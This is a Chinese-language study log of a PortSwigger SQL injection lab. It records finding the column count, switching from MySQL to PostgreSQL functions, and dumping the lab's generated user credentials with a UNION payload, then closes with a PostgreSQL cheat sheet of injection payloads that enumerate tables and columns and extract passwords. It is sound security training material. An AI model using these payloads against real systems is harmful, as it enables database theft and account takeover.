# PortSwigger SQLi Lab 5 记录（2026-12-20）

## 元信息

| 项 | 内容 |
|---|---|
| 题目 | SQL injection UNION attack, retrieving data from other tables |
| 链接 | https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables |
| 时间 | 2026-12-20 白天 |
| 独立完成 | 是（卡在 PostgreSQL 语法上，教练纠正后通过） |
| 结果 | ✅ Solved |

## 过程

1. 判列数 → **2 列，都是文本**（`' UNION SELECT 'abc','def'-- -` 能显示）。
2. 一开始按 MySQL 的思路写 `database()` / `group_concat` / `0x3a` → 500。
   后来查证：**Lab 5 的数据库是 PostgreSQL**，要用 PG 的函数。
3. 用 PG 语法取数：

```sql
' UNION SELECT username, password FROM users-- -
```

**结果（明文，PortSwigger 随机生成的密码，不是 MD5）**：

```
administrator:ap1a36a8xrk5cue6v86n
wiener:bnmvds6d28i8bzvsv5i1
carlos:hmgygms6zivbj0qf2rwd
```

4. 用 `administrator` / `ap1a36a8xrk5cue6v86n` 在登录页登录 → **Lab 5 Solved**。

## 卡点与结论

1. **先判断 DBMS，再选函数**：`database()`、`group_concat`、`0x3a` 只属于 MySQL；PG 用
   `current_database()`、`string_agg()`、`||`、`chr()`。
2. 这批密码是 20 位随机字母数字（含非十六进制字符）→ 是明文；MD5 是 32 位十六进制。
3. `UNION SELECT username, password FROM users-- -` 是 Labs 5 的最终 payload；
   能取到用户名密码，是因为原查询返回 2 列、两列都回显。

## PostgreSQL 速查（本 Lab 用到的）

```sql
' UNION SELECT current_database(),NULL-- -          -- 库名
' UNION SELECT version(),current_user-- -           -- 版本/用户
' UNION SELECT string_agg(table_name, ','),NULL FROM information_schema.tables WHERE table_schema='public'-- -
' UNION SELECT string_agg(column_name, ','),NULL FROM information_schema.columns WHERE table_schema='public' AND table_name='users'-- -
' UNION SELECT username, password FROM users-- -
' UNION SELECT string_agg(username || ':' || password, ','),NULL FROM users-- -
```
